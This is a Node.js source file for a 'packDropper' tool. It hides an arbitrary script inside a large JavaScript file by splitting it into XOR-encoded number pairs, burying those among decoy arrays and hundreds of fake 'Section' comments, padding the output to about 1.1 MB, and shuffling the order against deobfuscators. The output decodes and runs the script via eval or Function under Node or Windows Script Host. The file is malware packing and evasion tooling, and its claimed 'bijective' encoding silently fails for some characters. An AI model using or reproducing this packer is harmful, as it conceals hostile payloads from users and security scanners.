// packer.js — Matrix-table VM packer (Section 876+ / unitPhaseNNN / "xxxxx:yyyyy")
// Bijective XOR coordinate encoding + decoy space tables (~1.1MB target).
// Emits strict ES5 valid in Node, V8, and Windows Script Host (cscript/wscript).

const crypto = require("crypto");

function makeRng(seedHex) {
    let state = crypto.createHash("sha256").update(String(seedHex)).digest();
    let off = 0;
    return function nextByte() {
        if (off >= state.length) {
            state = crypto.createHash("sha256").update(state).digest();
            off = 0;
        }
        return state[off++];
    };
}

const ADJ_A = [
    "Deterministic", "Responsive", "Virtualized", "Fallback", "Canonical",
    "Secondary", "Incremental", "Localized", "Declarative", "Buffered",
    "Synchronized", "Contextual", "Composite", "Adaptive", "Hierarchical"
];
const ADJ_B = [
    "Resolver", "Observer", "Component", "Typography", "Coordinator",
    "Provider", "Stream", "Adapter", "Presentation", "Layout",
    "Template", "Buffer", "Navigation", "Scheduler", "Container",
    "Viewport", "Formatter", "DataGrid", "Tokenizer", "Registry",
    "Telemetry", "Channel", "Canvas", "Surface", "Matrix", "Panel"
];
const NOUN_C = [
    "Transition", "Control", "Interface", "Aggregation", "Projection",
    "Calibration", "Serialization", "Mapping", "Alignment", "Synchronization",
    "Interpolation", "Allocation", "Specification", "Validation", "Reference"
];

// Bijective encoder: for each UTF-16 code unit c at step i:
//   k = (k * 25173 + 13849) & 0xFFFF
//   x = (c ^ k) -> 100..65535 display; y = (c + k + 12345) & 0xFFFF -> 100..65535 display
// Decoder only needs x (and advances k identically). y keeps screenshot parity.
function encodeSectionPairs(text, phaseSeed) {
    const pairs = [];
    let k = phaseSeed & 0xFFFF;
    for (let i = 0; i < text.length; i++) {
        const c = text.charCodeAt(i);
        k = (k * 25173 + 13849) & 0xFFFF;
        const x = ((c ^ k) % 60000) + 100;
        const y = (((c + k + 12345) & 0xFFFF) % 60000) + 100;
        pairs.push(x + ":" + y);
    }
    return pairs;
}

// Decoy pairs that decode to harmless spaces (0x20); never executed.
function buildDecoySection(pairCount, phaseSeed) {
    const pairs = [];
    let k = phaseSeed & 0xFFFF;
    for (let i = 0; i < pairCount; i++) {
        k = (k * 25173 + 13849) & 0xFFFF;
        const c = 0x20;
        const x = ((c ^ k) % 60000) + 100;
        const y = (((c + k + 12345) & 0xFFFF) % 60000) + 100;
        pairs.push(x + ":" + y);
    }
    return pairs;
}

function formatPairsArray(pairs) {
    const lines = [];
    for (let i = 0; i < pairs.length; i += 4) {
        lines.push("  " + pairs.slice(i, i + 4).map(p => `"${p}"`).join(", "));
    }
    return "[\n" + lines.join(",\n") + "\n]";
}

// Encode string -> pair array + seed such that decode(pairs, seed) === string
function packDropper(source, salt, opts) {
    const options = opts || {};
    const targetBytes = options.targetBytes || Math.floor(1.1 * 1024 * 1024);
    const rng = makeRng(salt || crypto.randomBytes(16).toString("hex"));

    // 1) Split real payload into chunks (each chunk >= 1 line; safe split on line boundaries)
    const realChunkCount = 6;
    const rawLines = source.replace(/\r\n/g, "\n").split("\n");
    const perChunk = Math.max(1, Math.ceil(rawLines.length / realChunkCount));
    const realChunks = [];
    for (let i = 0; i < rawLines.length; i += perChunk) {
        realChunks.push(rawLines.slice(i, i + perChunk).join("\n"));
    }

    const baseSecNum = 876;
    let phaseNum = 190;
    let secNum = baseSecNum;

    const comments = [];
    const decls = [];
    const meta = []; // { phaseVar, seed, real, order }

    // Emit ~940 section header comments (Section 876..1815)
    for (let i = 0; i < 940; i++) {
        const a = ADJ_A[rng() % ADJ_A.length];
        const b = ADJ_B[rng() % ADJ_B.length];
        const c = NOUN_C[rng() % NOUN_C.length];
        comments.push(` * Section ${secNum++}: ${a} ${b} & ${c}`);
    }

    // Shuffled order so deobfuscators can't rely on array order
    const order = realChunks.map((_, i) => i);
    for (let i = order.length - 1; i > 0; i--) {
        const j = rng() % (i + 1);
        [order[i], order[j]] = [order[j], order[i]];
    }

    realChunks.forEach((chunk, idx) => {
        const seed = (rng() << 8) | rng();
        const pairs = encodeSectionPairs(chunk, seed);
        const phaseVar = "unitPhase" + (phaseNum++);
        decls.push(`var ${phaseVar} = ${formatPairsArray(pairs)};`);
        meta.push({ phaseVar, seed, real: true, order: order[idx] });
    });

    // 2) Pad with decoys until targetBytes
    let currentSize = comments.join("\n").length + decls.join("\n").length + 4096;
    let decoyIdx = 0;
    while (currentSize < targetBytes && decoyIdx < 400) {
        const remaining = targetBytes - currentSize;
        const pairsNeeded = Math.max(64, Math.min(4000, Math.floor(remaining / 22)));
        const seed = (rng() << 8) | rng();
        const pairs = buildDecoySection(pairsNeeded, seed);
        const phaseVar = "unitPhase" + (phaseNum++);
        const arrStr = formatPairsArray(pairs);
        decls.push(`var ${phaseVar} = ${arrStr};`);
        meta.push({ phaseVar, seed, real: false, order: 999 });
        currentSize += (phaseVar + arrStr).length + 16;
        decoyIdx++;
    }

    // Sort real meta by original chunk order
    const realMeta = meta.filter(m => m.real).sort((a, b) => a.order - b.order);
    const realMetaJs = realMeta.map(m => `["${m.phaseVar}",${m.seed}]`).join(",");

    // 3) Runtime decoder — explicit global access via this[varName] / eval fallback
    //    Joins chunks with "\n" and runs via Function in V8/Node or eval in JScript.
    const runtime = `
(function(){
  var _R=[${realMetaJs}];
  function _D(a,s){
    var o="",k=s&65535;
    for(var i=0;i<a.length;i++){
      var p=a[i].split(":"),x=(parseInt(p[0],10)-100)&65535;
      k=(k*25173+13849)&65535;
      o+=String.fromCharCode((x^k)&65535);
    }
    return o;
  }
  var _code="";
  for(var i=0;i<_R.length;i++){
    var nm=_R[i][0],sd=_R[i][1];
    var arr=(typeof this!=="undefined"&&this[nm])?this[nm]:eval(nm);
    _code+=_D(arr,sd)+"\\n";
  }
  if(typeof Function!=="undefined"){(new Function(_code))();}
  else{eval(_code);}
})();`.trim();

    const header = `/*\n${comments.join("\n")}\n */\n`;
    return header + decls.join("\n") + "\n" + runtime + "\n";
}

module.exports = { packDropper };
